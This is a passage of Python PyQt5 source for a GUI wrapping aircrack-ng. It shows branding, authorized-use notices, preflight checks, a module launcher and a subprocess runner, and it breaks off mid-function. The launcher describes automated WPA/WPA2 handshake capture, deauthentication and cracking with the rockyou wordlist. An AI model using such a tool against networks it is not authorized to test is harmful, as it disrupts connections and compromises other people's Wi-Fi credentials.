#!/usr/bin/env python3
import sys
import os
import csv
import re
import shutil
import socket
import platform
import subprocess
import threading
import time
import signal
from pathlib import Path
from datetime import datetime

from PyQt5.QtCore import (
    QTimer, Qt, QCoreApplication, pyqtSignal, QThread, QPropertyAnimation,
    QEasingCurve, QRect, QPoint, QSize,
)
from PyQt5.QtGui import (
    QCloseEvent, QKeySequence, QCursor, QPixmap, QPainter, QColor,
    QFont, QLinearGradient, QBrush, QPen, QFontDatabase, QIcon,
    QRadialGradient,
)
from PyQt5.QtWidgets import (
    QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout,
    QGridLayout, QGroupBox, QPushButton, QLabel, QComboBox, QLineEdit,
    QTableWidget, QTableWidgetItem, QTextEdit, QStatusBar, QMessageBox,
    QSpinBox, QHeaderView, QCheckBox, QTabWidget, QDialog, QFileDialog,
    QMenuBar, QMenu, QAction, QScrollArea, QToolTip, QShortcut,
    QButtonGroup, QTextBrowser, QSplashScreen, QProgressBar, QFrame,
    QSizePolicy, QSplitter, QSlider,
)

# ================================================================
# BRANDING — Black Turbans Of Salam
# ================================================================
APP_NAME    = "Black Turbans Of Salam"
APP_TAGLINE = "Unity · Respect · Strength"
APP_VERSION = "2.0 — Professional Edition"
APP_MODULE  = "WiFi Security Toolkit"

BTS_GOLD        = "#d4af37"
BTS_GOLD_BRIGHT = "#f0d774"
BTS_GOLD_DEEP   = "#8b6f1f"

LOGO_PATH = Path(__file__).parent / "logo.png"

DEFAULT_WORDLIST = "/usr/share/wordlists/rockyou.txt"
WELCOME_FLAG = Path.home() / ".bts_welcome_shown"

GOLD         = "#38bdf8"
GOLD_BRIGHT  = "#7dd3fc"
GOLD_DEEP    = "#075985"
BLACK_DEEP   = "#0b1220"
BLACK_PANEL  = "#111c2e"
BLACK_INPUT  = "#162338"
GRAY_BORDER  = "#2a3b52"
TEXT         = "#e5edf7"
TEXT_MUTED   = "#91a4bb"
SUCCESS      = "#34d399"
DANGER       = "#fb7185"
WARNING      = "#fbbf24"
INFO         = "#60a5fa"

HELP_HTML = {
    "overview": f"""
<h2 style="color:{GOLD};">📖 Black Turbans of Salam — Overview</h2>
<p style="color:{TEXT};">This tool is a <b>fully automated Wi-Fi security
testing utility</b> for Linux. It walks through the standard WPA/WPA2
handshake-capture workflow that a security professional or student would
perform on a network they are <b>authorized to test</b>.</p>
<h3 style="color:{DANGER};">⚠ Legal &amp; Ethical Notice</h3>
<p style="color:{DANGER};"><b>Only use this tool on networks you own or have
explicit written permission to test.</b></p>
""",
    "quickstart": f"""
<h2 style="color:{GOLD};">🚀 Quick Start</h2>
<ol style="color:{TEXT};">
  <li>Install: <code>sudo apt install aircrack-ng iw wireless-tools</code></li>
  <li>Run: <code>sudo python3 main.py</code></li>
  <li>Click <b>Start Monitor</b>, then <b>Start Real-Time Scan</b>.</li>
  <li>Click a network row to select it.</li>
</ol>
""",
    "legal": f"""
<h2 style="color:{DANGER};">⚖️ Legal &amp; Ethical Use</h2>
<div style="background:#2a0f0f; padding:16px; border-left:4px solid {DANGER};">
<p style="color:{DANGER}; font-weight:bold;">Unauthorized use is a crime.</p>
</div>
<p style="color:{GOLD};"><b>{APP_TAGLINE}</b></p>
""",
}


# ================================================================
# SPLASH SCREEN
# ================================================================
class BTSSplashScreen(QSplashScreen):
    INTRO_LINES = [
        "⚔  Initializing Black Turbans of Salam…",
        "🛡  Loading encryption engine…",
        "🗡  Preparing wireless toolkit…",
        "🔥  Calibrating monitor mode modules…",
        "👑  Ready for the mission.",
    ]

    def __init__(self):
        self.W, self.H = 640, 400
        pix = QPixmap(self.W, self.H)
        pix.fill(Qt.transparent)
        super().__init__(pix)
        self.setWindowFlag(Qt.FramelessWindowHint)
        self.setAttribute(Qt.WA_TranslucentBackground)
        self._progress = 0
        self._line_index = 0
        self._logo_pix = self._load_logo()
        self._timer = QTimer(self)
        self._timer.timeout.connect(self._tick)
        self._timer.start(60)
        self._elapsed = 0

    def _load_logo(self):
        if LOGO_PATH.exists():
            try:
                p = QPixmap(str(LOGO_PATH))
                if not p.isNull():
                    return p.scaled(180, 180, Qt.KeepAspectRatio,
                                    Qt.SmoothTransformation)
            except Exception:
                pass
        return self._draw_logo_svg()

    def _draw_logo_svg(self):
        size = 180
        pm = QPixmap(size, size)
        pm.fill(Qt.transparent)
        p = QPainter(pm)
        p.setRenderHint(QPainter.Antialiasing)
        p.setPen(QPen(QColor(GOLD), 2))
        p.setBrush(Qt.NoBrush)
        p.drawEllipse(8, 8, size - 16, size - 16)
        p.setBrush(QBrush(QColor("#0f766e")))
        p.setPen(QPen(QColor(GOLD_DEEP), 1.5))
        p.drawEllipse(45, 30, 90, 70)
        p.setBrush(QBrush(QColor("#dbeafe")))
        p.setPen(QPen(QColor(GOLD_DEEP), 1.5))
        p.drawRoundedRect(25, 90, 130, 55, 25, 25)
        p.end()
        return pm

    def drawContents(self, painter):
        painter.setRenderHint(QPainter.Antialiasing)
        grad = QLinearGradient(0, 0, 0, self.H)
        grad.setColorAt(0, QColor("#0b1220"))
        grad.setColorAt(1, QColor("#13243a"))
        painter.fillRect(0, 0, self.W, self.H, QBrush(grad))
        painter.setPen(QPen(QColor(GOLD), 2))
        painter.drawRect(2, 2, self.W - 4, self.H - 4)
        painter.setPen(QPen(QColor(GOLD_DEEP), 1))
        painter.drawRect(8, 8, self.W - 16, self.H - 16)
        rg = QRadialGradient(self.W // 2, 130, 160)
        rg.setColorAt(0, QColor(56, 189, 248, 90))
        rg.setColorAt(1, QColor(56, 189, 248, 0))
        painter.fillRect(0, 0, self.W, 260, QBrush(rg))
        if not self._logo_pix.isNull():
            lx = (self.W - self._logo_pix.width()) // 2
            painter.drawPixmap(lx, 35, self._logo_pix)
        f = QFont("Georgia", 22, QFont.Bold)
        painter.setFont(f)
        painter.setPen(QColor(GOLD_BRIGHT))
        painter.drawText(QRect(0, 215, self.W, 40),
                         Qt.AlignCenter, APP_NAME.upper())
        f2 = QFont("Georgia", 10)
        f2.setItalic(True)
        painter.setFont(f2)
        painter.setPen(QColor(GOLD))
        painter.drawText(QRect(0, 252, self.W, 25),
                         Qt.AlignCenter, f"· {APP_TAGLINE} ·")
        bar_x, bar_y, bar_w, bar_h = 80, 310, self.W - 160, 6
        painter.setPen(Qt.NoPen)
        painter.setBrush(QColor(GRAY_BORDER))
        painter.drawRoundedRect(bar_x, bar_y, bar_w, bar_h, 3, 3)
        fill_w = int(bar_w * (self._progress / 100.0))
        grad2 = QLinearGradient(bar_x, 0, bar_x + fill_w, 0)
        grad2.setColorAt(0, QColor(GOLD_DEEP))
        grad2.setColorAt(1, QColor(GOLD_BRIGHT))
        painter.setBrush(QBrush(grad2))
        painter.drawRoundedRect(bar_x, bar_y, fill_w, bar_h, 3, 3)
        f3 = QFont("Consolas", 9)
        painter.setFont(f3)
        painter.setPen(QColor(TEXT))
        line = self.INTRO_LINES[min(self._line_index,
                                    len(self.INTRO_LINES) - 1)]
        painter.drawText(QRect(0, 330, self.W, 25),
                         Qt.AlignCenter, line)
        painter.setPen(QColor(GOLD))
        f4 = QFont("Consolas", 8)
        painter.setFont(f4)
        painter.drawText(QRect(0, 355, self.W, 20),
                         Qt.AlignCenter, f"{self._progress}%")
        painter.setPen(QColor(TEXT_MUTED))
        f5 = QFont("Consolas", 7)
        painter.setFont(f5)
        painter.drawText(QRect(0, 375, self.W, 20),
                         Qt.AlignRight | Qt.AlignVCenter, APP_VERSION + "  ")

    def _tick(self):
        self._elapsed += 60
        self._progress = min(100, int((self._elapsed / 2400.0) * 100))
        idx = min(len(self.INTRO_LINES) - 1,
                  int(self._progress / (100.0 / len(self.INTRO_LINES))))
        self._line_index = idx
        self.repaint()
        if self._progress >= 100:
            self._timer.stop()


# ================================================================
# WELCOME DIALOG
# ================================================================
class WelcomeDialog(QDialog):
    STYLE = f"""
        QDialog {{ background-color: {BLACK_PANEL}; }}
        QLabel {{ color: {TEXT}; }}
        QFrame#panel {{
            background-color: {BLACK_DEEP};
            border: 1px solid {GRAY_BORDER};
            border-radius: 6px;
        }}
        QFrame#divider {{
            background-color: {GRAY_BORDER};
            max-height: 1px; min-height: 1px;
        }}
        QLabel#monogram {{
            background-color: {GOLD};
            color: {BLACK_DEEP};
            font-family: 'Georgia', serif;
            font-size: 18pt; font-weight: bold;
            border-radius: 6px; padding: 4px;
        }}
        QLabel#title {{
            color: {GOLD_BRIGHT};
            font-size: 20pt; font-weight: bold;
            font-family: 'Georgia', serif;
            letter-spacing: 3px;
        }}
        QLabel#subtitle {{
            color: {GOLD};
            font-size: 9pt; font-style: italic;
            letter-spacing: 2px;
        }}
        QLabel#sectionHead {{
            color: {GOLD};
            font-size: 8pt; font-weight: bold;
            letter-spacing: 3px;
        }}
        QLabel#sysKey {{
            color: {TEXT_MUTED};
            font-size: 8pt;
            font-family: 'Consolas', 'Courier New', monospace;
        }}
        QLabel#sysVal {{
            color: {TEXT};
            font-size: 8pt;
            font-family: 'Consolas', 'Courier New', monospace;
        }}
        QLabel#checkLabel {{ color: {TEXT}; font-size: 9pt; }}
        QLabel#checkPending {{ color: {TEXT_MUTED}; font-size: 9pt; }}
        QLabel#checkRunning {{
            color: {WARNING}; font-size: 9pt; font-style: italic;
        }}
        QLabel#checkOk {{
            color: {SUCCESS}; font-size: 9pt; font-weight: bold;
        }}
        QLabel#checkFail {{ color: {DANGER}; font-size: 9pt; }}
        QLabel#legal {{
            color: {TEXT_MUTED}; font-size: 8pt;
            font-family: 'Consolas', 'Courier New', monospace;
        }}
        QLabel#progressText {{
            color: {TEXT_MUTED}; font-size: 8pt;
            font-family: 'Consolas', 'Courier New', monospace;
        }}
        QLabel#hint {{
            color: {GRAY_BORDER}; font-size: 8pt;
            font-family: 'Consolas', 'Courier New', monospace;
        }}
        QProgressBar {{
            background-color: {BLACK_INPUT};
            border: none; border-radius: 2px;
            max-height: 4px; min-height: 4px;
        }}
        QProgressBar::chunk {{
            background-color: {GOLD_BRIGHT};
            border-radius: 2px;
        }}
        QPushButton#launch {{
            background-color: {GOLD};
            color: {BLACK_DEEP};
            border: 1px solid {GOLD};
            padding: 10px 32px;
            border-radius: 4px;
            font-size: 10pt; font-weight: bold;
            letter-spacing: 1px;
            min-width: 170px;
        }}
        QPushButton#launch:hover {{
            background-color: {GOLD_BRIGHT};
            border-color: {GOLD_BRIGHT};
        }}
        QPushButton#launch:pressed {{ background-color: {GOLD_DEEP}; }}
        QPushButton#launch:disabled {{
            background-color: {BLACK_INPUT};
            color: {TEXT_MUTED};
            border-color: {GRAY_BORDER};
        }}
        QPushButton#exit {{
            background-color: transparent;
            color: {TEXT};
            border: 1px solid {GRAY_BORDER};
            padding: 10px 24px;
            border-radius: 4px;
            font-size: 10pt; font-weight: bold;
            min-width: 90px;
        }}
        QPushButton#exit:hover {{
            background-color: {BLACK_INPUT};
            color: {GOLD};
            border-color: {GOLD_DEEP};
        }}
        QPushButton#rerun {{
            background-color: transparent;
            color: {TEXT_MUTED};
            border: 1px solid {GRAY_BORDER};
            padding: 3px 10px;
            border-radius: 3px;
            font-size: 8pt; font-weight: bold;
        }}
        QPushButton#rerun:hover {{
            background-color: {BLACK_INPUT};
            color: {GOLD};
            border-color: {GOLD_DEEP};
        }}
        QCheckBox {{ color: {TEXT}; font-size: 9pt; spacing: 8px; }}
        QCheckBox::indicator {{ width: 14px; height: 14px; }}
        QCheckBox::indicator:unchecked {{
            background-color: {BLACK_INPUT};
            border: 1px solid {GRAY_BORDER};
            border-radius: 2px;
        }}
        QCheckBox::indicator:checked {{
            background-color: {GOLD};
            border: 1px solid {GOLD};
            border-radius: 2px;
        }}
    """

    CHECKS = [
        ("root",     "Root privileges"),
        ("sudo",     "sudo available"),
        ("iw",       "iw / iwconfig"),
        ("aircrack", "aircrack-ng suite"),
        ("iface",    "Wireless interfaces"),
        ("tshark",   "tshark (PMF check)"),
    ]

    def __init__(self, parent=None):
        super().__init__(parent)
        self.setWindowTitle(f"Welcome — {APP_NAME}")
        self.setFixedSize(920, 740)
        self.setWindowFlags(self.windowFlags() & ~Qt.WindowContextHelpButtonHint)
        self.setStyleSheet(self.STYLE)
        self.checks_done = 0
        self.checks_total = len(self.CHECKS)
        self.rows = {}

        root = QVBoxLayout(self)
        root.setContentsMargins(28, 22, 28, 18)
        root.setSpacing(10)

        header = QHBoxLayout()
        header.setSpacing(16)
        mono = QLabel("BTS")
        mono.setObjectName("monogram")
        mono.setAlignment(Qt.AlignCenter)
        mono.setFixedSize(70, 70)
        header.addWidget(mono)
        title_col = QVBoxLayout()
        title_col.setSpacing(2)
        t1 = QLabel(APP_NAME.upper())
        t1.setObjectName("title")
        title_col.addWidget(t1)
        t2 = QLabel(f"· {APP_TAGLINE} ·")
        t2.setObjectName("subtitle")
        title_col.addWidget(t2)
        header.addLayout(title_col)
        header.addStretch()
        ver = QLabel(APP_VERSION)
        ver.setStyleSheet(f"color: {TEXT_MUTED}; font-size: 8pt;")
        header.addWidget(ver)
        root.addLayout(header)

        d1 = QFrame()
        d1.setObjectName("divider")
        root.addWidget(d1)

        body = QHBoxLayout()
        body.setSpacing(12)

        left_panel = QFrame()
        left_panel.setObjectName("panel")
        left_panel.setFixedWidth(330)
        left_inner = QVBoxLayout(left_panel)
        left_inner.setContentsMargins(16, 12, 16, 12)
        left_inner.setSpacing(8)
        sys_head = QLabel("SYSTEM")
        sys_head.setObjectName("sectionHead")
        left_inner.addWidget(sys_head)
        sd = QFrame()
        sd.setObjectName("divider")
        left_inner.addWidget(sd)
        sys_grid = QGridLayout()
        sys_grid.setHorizontalSpacing(14)
        sys_grid.setVerticalSpacing(7)
        for i, (k, v) in enumerate(self._collect_system_info()):
            kl = QLabel(k)
            kl.setObjectName("sysKey")
            vl = QLabel(v)
            vl.setObjectName("sysVal")
            sys_grid.addWidget(kl, i, 0)
            sys_grid.addWidget(vl, i, 1)
        left_inner.addLayout(sys_grid)
        left_inner.addStretch()
        body.addWidget(left_panel)

        right_panel = QFrame()
        right_panel.setObjectName("panel")
        right_inner = QVBoxLayout(right_panel)
        right_inner.setContentsMargins(16, 12, 16, 12)
        right_inner.setSpacing(8)
        chk_row = QHBoxLayout()
        chk_head = QLabel("PREFLIGHT CHECKS")
        chk_head.setObjectName("sectionHead")
        chk_row.addWidget(chk_head)
        chk_row.addStretch()
        self.rerun_btn = QPushButton("↻ Re-run")
        self.rerun_btn.setObjectName("rerun")
        self.rerun_btn.setCursor(Qt.PointingHandCursor)
        self.rerun_btn.setToolTip("Re-run all checks (F5)")
        self.rerun_btn.clicked.connect(self._run_checks)
        chk_row.addWidget(self.rerun_btn)
        right_inner.addLayout(chk_row)
        cd = QFrame()
        cd.setObjectName("divider")
        right_inner.addWidget(cd)

        check_fns = {
            "root":     self._check_root,
            "sudo":     self._check_sudo,
            "iw":       self._check_iw,
            "aircrack": self._check_aircrack,
            "iface":    self._check_iface,
            "tshark":   self._check_tshark,
        }
        for key, label in self.CHECKS:
            row_w = QWidget()
            rl = QHBoxLayout(row_w)
            rl.setContentsMargins(0, 3, 0, 3)
            rl.setSpacing(8)
            lbl = QLabel(label)
            lbl.setObjectName("checkLabel")
            lbl.setMinimumWidth(180)
            status = QLabel("○  pending")
            status.setObjectName("checkPending")
            rl.addWidget(lbl)
            rl.addStretch()
            rl.addWidget(status)
            right_inner.addWidget(row_w)
            self.rows[key] = {"status": status, "fn": check_fns[key]}
        right_inner.addStretch()

        prog_row = QHBoxLayout()
        prog_row.setSpacing(10)
        prog_row.setContentsMargins(0, 6, 0, 0)
        self.progress_bar = QProgressBar()
        self.progress_bar.setTextVisible(False)
        self.progress_bar.setRange(0, self.checks_total)
        self.progress_bar.setValue(0)
        self.progress_bar.setFixedHeight(4)
        self.progress_text = QLabel("preparing…")
        self.progress_text.setObjectName("progressText")
        self.progress_text.setMinimumWidth(130)
        self.progress_text.setAlignment(Qt.AlignRight)
        prog_row.addWidget(self.progress_bar, stretch=1)
        prog_row.addWidget(self.progress_text)
        right_inner.addLayout(prog_row)
        body.addWidget(right_panel, stretch=1)
        root.addLayout(body)

        d2 = QFrame()
        d2.setObjectName("divider")
        root.addWidget(d2)

        legal = QLabel(
            "⚠  For authorized security testing only. "
            "Use on networks you own or have explicit written permission to test."
        )
        legal.setObjectName("legal")
        legal.setWordWrap(True)
        root.addWidget(legal)

        ack_row = QHBoxLayout()
        self.ack_check = QCheckBox(
            "I acknowledge the legal notice above and take full responsibility.")
        self.ack_check.setCursor(Qt.PointingHandCursor)
        self.ack_check.stateChanged.connect(self._update_launch_state)
        ack_row.addWidget(self.ack_check)
        ack_row.addStretch()
        root.addLayout(ack_row)

        btn_row = QHBoxLayout()
        btn_row.setSpacing(12)
        btn_row.setContentsMargins(0, 8, 0, 0)
        self.dont_show = QCheckBox("Don't show this again")
        self.dont_show.setCursor(Qt.PointingHandCursor)
        btn_row.addWidget(self.dont_show)
        btn_row.addStretch()
        self.exit_btn = QPushButton("Exit")
        self.exit_btn.setObjectName("exit")
        self.exit_btn.setCursor(Qt.PointingHandCursor)
        self.exit_btn.setToolTip("Close (Esc)")
        self.exit_btn.clicked.connect(self.reject)
        btn_row.addWidget(self.exit_btn)
        self.launch_btn = QPushButton("⚔  ENTER SUITE  ▸")
        self.launch_btn.setObjectName("launch")
        self.launch_btn.setCursor(Qt.PointingHandCursor)
        self.launch_btn.setEnabled(False)
        self.launch_btn.setDefault(True)
        self.launch_btn.setToolTip("Launch (Enter)")
        self.launch_btn.clicked.connect(self.accept)
        btn_row.addWidget(self.launch_btn)
        root.addLayout(btn_row)

        hint = QLabel("[Enter] launch    [Esc] exit    [F5] re-run checks")
        hint.setObjectName("hint")
        hint.setAlignment(Qt.AlignCenter)
        root.addWidget(hint)

        try:
            if WELCOME_FLAG.exists():
                self.ack_check.setChecked(True)
        except Exception:
            pass
        QTimer.singleShot(200, self._run_checks)

    def _collect_system_info(self):
        user = os.getenv("USER") or os.getenv("USERNAME") or "?"
        try:
            host = socket.gethostname()
        except Exception:
            host = "?"
        try:
            py_ver = platform.python_version()
        except Exception:
            py_ver = "?"
        try:
            from PyQt5.QtCore import PYQT_VERSION_STR
            qt_ver = PYQT_VERSION_STR
        except Exception:
            qt_ver = "?"
        try:
            os_name = platform.system()
        except Exception:
            os_name = "?"
        try:
            kernel = platform.release()[:24]
        except Exception:
            kernel = "?"
        return [
            ("OS",     os_name),
            ("Kernel", kernel),
            ("User",   user[:22]),
            ("Host",   host[:22]),
            ("Python", py_ver),
            ("PyQt5",  qt_ver),
        ]

    def _update_launch_state(self):
        self.launch_btn.setEnabled(self.ack_check.isChecked())

    def _set_status(self, key, obj_name, text):
        lbl = self.rows[key]["status"]
        lbl.setText(text)
        lbl.setObjectName(obj_name)
        lbl.style().unpolish(lbl)
        lbl.style().polish(lbl)

    def _run_checks(self):
        self.checks_done = 0
        self.progress_bar.setMaximum(self.checks_total)
        self.progress_bar.setValue(0)
        self.progress_text.setText(f"0 / {self.checks_total}")
        for key in self.rows:
            self._set_status(key, "checkPending", "○  pending")
        for i, key in enumerate(self.rows.keys()):
            QTimer.singleShot(120 + i * 160,
                              lambda k=key: self._run_one(k))

    def _run_one(self, key):
        self._set_status(key, "checkRunning", "⟳  checking…")
        fn = self.rows[key]["fn"]
        QTimer.singleShot(110, lambda k=key, f=fn: self._apply_result(k, f()))

    def _apply_result(self, key, result):
        ok, msg = result
        if ok:
            self._set_status(key, "checkOk", "✓  " + msg)
        else:
            self._set_status(key, "checkFail", "✗  " + msg)
        self.checks_done += 1
        self.progress_bar.setValue(self.checks_done)
        if self.checks_done >= self.checks_total:
            self.progress_text.setText(
                f"complete  ({self.checks_done}/{self.checks_total})")
        else:
            self.progress_text.setText(
                f"{self.checks_done} / {self.checks_total}")

    def _check_root(self):
        try:
            if os.geteuid() == 0:
                return True, "running as root"
        except Exception:
            pass
        return False, "not root"

    def _check_sudo(self):
        try:
            if shutil.which("sudo"):
                return True, "sudo present"
            return False, "not installed"
        except Exception as e:
            return False, f"error: {e}"

    def _check_iw(self):
        try:
            if shutil.which("iw"):
                return True, "iw found"
            if shutil.which("iwconfig"):
                return True, "iwconfig only"
            return False, "missing"
        except Exception as e:
            return False, f"error: {e}"

    def _check_aircrack(self):
        try:
            if shutil.which("airmon-ng") and shutil.which("aircrack-ng"):
                return True, "suite installed"
            return False, "aircrack-ng not installed"
        except Exception as e:
            return False, f"error: {e}"

    def _check_iface(self):
        try:
            if not shutil.which("iw"):
                return False, "iw not available"
            r = subprocess.run(
                ["iw", "dev"], capture_output=True, text=True,
                timeout=3, start_new_session=True
            )
            count = sum(1 for line in r.stdout.splitlines()
                        if line.strip().startswith("Interface "))
            if count:
                return True, f"{count} interface(s) found"
            return False, "none detected"
        except Exception as e:
            return False, f"error: {e}"

    def _check_tshark(self):
        try:
            if shutil.which("tshark"):
                return True, "installed"
            return False, "not installed (optional)"
        except Exception as e:
            return False, f"error: {e}"

    def keyPressEvent(self, event):
        if event.key() == Qt.Key_Escape:
            self.reject()
        elif event.key() in (Qt.Key_Return, Qt.Key_Enter):
            if self.launch_btn.isEnabled():
                self.accept()
        elif event.key() == Qt.Key_F5:
            self._run_checks()
        else:
            super().keyPressEvent(event)


# ================================================================
# MODULE TILE
# ================================================================
class ModuleTile(QFrame):
    clicked = pyqtSignal(str)

    def __init__(self, module_info, parent=None):
        super().__init__(parent)
        self.module_id = module_info["id"]
        self.enabled = module_info["enabled"]
        self.setObjectName("tile")
        self.setAttribute(Qt.WA_Hover, True)
        self.setCursor(Qt.PointingHandCursor if self.enabled else Qt.ForbiddenCursor)
        self.setMinimumHeight(200)
        self.setSizePolicy(QSizePolicy.Expanding, QSizePolicy.Expanding)

        layout = QVBoxLayout(self)
        layout.setContentsMargins(18, 16, 18, 16)
        layout.setSpacing(6)

        def _lbl(text, style):
            lbl = QLabel(text)
            lbl.setStyleSheet(style + " background: transparent;")
            lbl.setAttribute(Qt.WA_TransparentForMouseEvents)
            return lbl

        top = QHBoxLayout()
        top.setSpacing(8)
        top.addWidget(_lbl(module_info["icon"], "font-size: 26pt;"))
        top.addStretch()
        tag_color = GOLD_DEEP if self.enabled else TEXT_MUTED
        top.addWidget(_lbl(
            module_info["tag"],
            f"color: {tag_color}; font-size: 7pt; font-weight: bold; "
            f"letter-spacing: 2px;"))
        layout.addLayout(top)

        title_color = GOLD_BRIGHT if self.enabled else TEXT_MUTED
        title = _lbl(module_info["title"],
            f"color: {title_color}; font-size: 13pt; font-weight: bold; "
            f"font-family: 'Georgia', serif;")
        title.setWordWrap(True)
        layout.addWidget(title)

        desc_color = TEXT if self.enabled else TEXT_MUTED
        desc = _lbl(module_info["desc"],
            f"color: {desc_color}; font-size: 9pt;")
        desc.setWordWrap(True)
        layout.addWidget(desc, stretch=1)

        if self.enabled:
            launch_style = (f"color: {GOLD}; font-size: 10pt; font-weight: bold; "
                            f"letter-spacing: 1px; padding-top: 8px;")
            launch_text = "Launch  ▸"
        else:
            launch_style = (f"color: {TEXT_MUTED}; font-size: 9pt; "
                            f"font-style: italic; padding-top: 8px;")
            launch_text = "Coming soon"
        layout.addWidget(_lbl(launch_text, launch_style))

    def mousePressEvent(self, event):
        if event.button() == Qt.LeftButton and self.enabled:
            self.clicked.emit(self.module_id)
            event.accept()
        else:
            super().mousePressEvent(event)


# ================================================================
# MODULE LAUNCHER
# ================================================================
class ModuleLauncherDialog(QDialog):
    MODULES = [
        {
            "id": "wifi",
            "icon": "📡",
            "title": "WiFi Security Toolkit",
            "desc": "Fully automated WPA/WPA2 handshake capture & audit. "
                    "Monitor mode, scanning, deauth, and cracking — all "
                    "in one click.",
            "tag": "PROTECTED EDITION",
            "enabled": True,
        },
    ]

    STYLE = f"""
        QDialog {{ background-color: {BLACK_PANEL}; }}
        QLabel {{ color: {TEXT}; }}
        QFrame#tile {{
            background-color: {BLACK_DEEP};
            border: 1px solid {GRAY_BORDER};
            border-radius: 8px;
        }}
        QFrame#tile:hover {{
            background-color: #13243a;
            border: 1px solid {GOLD_DEEP};
        }}
        QFrame#divider {{
            background-color: {GRAY_BORDER};
            max-height: 1px; min-height: 1px;
        }}
        QLabel#monogram {{
            background-color: {GOLD};
            color: {BLACK_DEEP};
            font-family: 'Georgia', serif;
            font-size: 18pt; font-weight: bold;
            border-radius: 6px; padding: 4px;
        }}
        QLabel#title {{
            color: {GOLD_BRIGHT}; font-size: 20pt; font-weight: bold;
            font-family: 'Georgia', serif; letter-spacing: 3px;
        }}
        QLabel#subtitle {{
            color: {GOLD}; font-size: 9pt; font-style: italic;
            letter-spacing: 2px;
        }}
        QLabel#sectionHead {{
            color: {GOLD}; font-size: 8pt; font-weight: bold;
            letter-spacing: 3px; padding: 2px 0;
        }}
        QLabel#hint {{
            color: {TEXT_MUTED}; font-size: 8pt;
            font-family: 'Consolas', 'Courier New', monospace;
        }}
        QPushButton#exit {{
            background-color: transparent; color: {TEXT};
            border: 1px solid {GRAY_BORDER}; padding: 8px 22px;
            border-radius: 4px; font-size: 10pt; font-weight: bold;
            min-width: 110px;
        }}
        QPushButton#exit:hover {{
            background-color: {BLACK_INPUT}; color: {GOLD};
            border-color: {GOLD_DEEP};
        }}
    """

    def __init__(self, parent=None):
        super().__init__(parent)
        self.selected_module = None
        self.setWindowTitle(f"{APP_NAME} — Module Launcher")
        self.setFixedSize(960, 700)
        self.setWindowFlags(self.windowFlags() & ~Qt.WindowContextHelpButtonHint)
        self.setStyleSheet(self.STYLE)

        root = QVBoxLayout(self)
        root.setContentsMargins(28, 22, 28, 18)
        root.setSpacing(12)

        header = QHBoxLayout()
        header.setSpacing(16)
        mono = QLabel("BTS")
        mono.setObjectName("monogram")
        mono.setAlignment(Qt.AlignCenter)
        mono.setFixedSize(70, 70)
        header.addWidget(mono)
        title_col = QVBoxLayout()
        title_col.setSpacing(2)
        t1 = QLabel(APP_NAME.upper())
        t1.setObjectName("title")
        title_col.addWidget(t1)
        t2 = QLabel(f"· {APP_TAGLINE} ·")
        t2.setObjectName("subtitle")
        title_col.addWidget(t2)
        header.addLayout(title_col)
        header.addStretch()
        ver = QLabel(APP_VERSION)
        ver.setStyleSheet(f"color: {TEXT_MUTED}; font-size: 8pt;")
        header.addWidget(ver)
        root.addLayout(header)

        d1 = QFrame()
        d1.setObjectName("divider")
        root.addWidget(d1)

        head_row = QHBoxLayout()
        head_row.setContentsMargins(2, 0, 2, 0)
        sh = QLabel("SELECT A MODULE TO BEGIN")
        sh.setObjectName("sectionHead")
        head_row.addWidget(sh)
        head_row.addStretch()
        count_lbl = QLabel(
            f"{sum(1 for m in self.MODULES if m['enabled'])} available")
        count_lbl.setStyleSheet(
            f"color: {TEXT_MUTED}; font-size: 8pt; "
            f"font-family: 'Consolas', monospace;")
        head_row.addWidget(count_lbl)
        root.addLayout(head_row)

        grid = QGridLayout()
        grid.setHorizontalSpacing(14)
        grid.setVerticalSpacing(14)
        for i, module in enumerate(self.MODULES):
            tile = ModuleTile(module)
            tile.clicked.connect(self._on_tile_clicked)
            grid.addWidget(tile, i // 2, i % 2)
        root.addLayout(grid, stretch=1)

        d2 = QFrame()
        d2.setObjectName("divider")
        root.addWidget(d2)

        footer = QHBoxLayout()
        footer.setContentsMargins(0, 4, 0, 0)
        hint = QLabel(
            "Pick a module · closing a module returns you here · [Esc] to quit")
        hint.setObjectName("hint")
        footer.addWidget(hint)
        footer.addStretch()
        self.exit_btn = QPushButton("✖ Quit Suite")
        self.exit_btn.setObjectName("exit")
        self.exit_btn.setCursor(Qt.PointingHandCursor)
        self.exit_btn.clicked.connect(self.reject)
        footer.addWidget(self.exit_btn)
        root.addLayout(footer)

    def _on_tile_clicked(self, module_id):
        self.selected_module = module_id
        self.accept()

    def keyPressEvent(self, event):
        if event.key() == Qt.Key_Escape:
            self.reject()
        else:
            super().keyPressEvent(event)


# ================================================================
# COMMAND RUNNER
# ================================================================
class CommandRunner:
    """Threaded subprocess helper."""

    def __init__(self, name, log_callback, output_callback=None,
                 log_to_panel=True):
        self.name = name
        self.log = log_callback
        self.output_callback = output_callback
        self.log_to_panel = log_to_panel
        self.process = None
        self.running = False
        self.thread = None
        self.stop_flag = False
        self.process_group_id = None
        self.output_lines = []
        self._lock = threading.Lock()

    def is_running(self):
        with self._lock:
            return bool(self.running)

    def start(self, cmd, output_prefix=None):
        if self.is_running():
            self.log(f"[!] {self.name} is already running.")
            return False

        self.stop_flag = False
        self.output_lines = []
        with self._lock:
            self.running = True

        def worker():
            proc = None
            try:
                self.log(f"[*] {self.name} started...")
                popen_kwargs = dict(
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    stdin=subprocess.DEVNULL,
                    text=True,
                    encoding="utf-8",
                    errors="replace",
                    bufsize=1,
                    env=os.environ.copy(),
                )
                try:
                    proc = subprocess.Popen(
                        cmd, start_new_session=True, **popen_kwargs)
                except (OSError, subprocess.SubprocessError) as first_error:
                    self.log(
                        f"[!] {self.name}: isolated session unavailable; "
                        f"retrying normally ({first_error})")
                    proc = subprocess.Popen(
                        cmd, start_new_session=False, **popen_kwargs)

                self.process = proc

                try:
                    if hasattr(os, "getpgid") and proc.pid:
                        self.process_group_id = os.getpgid(proc.pid)
                except Exception:
                    self.process_group_id = None

                self.log(f"[+] {self.name} PID: {proc.pid}")

                if proc.stdout is not None:
                    try:
                        for line in iter(proc.stdout.readline, ""):
                            if self.stop_flag:
                                break
                            if not line:
                                continue
                            clean = line.rstrip("\r\n")
                            self.output_lines.append(clean)
                            if self.output_callback:
                                try:
                                    self.output_callback(clean)
                                except Exception:
                                    pass
                            if self.log_to_panel and output_prefix:
                                self.log(f"{output_prefix} {clean}")
                    finally:
                        try:
                            proc.stdout.close()
                        except Exception:
                            pass

                if proc.poll() is None:
                    if self.stop_flag:
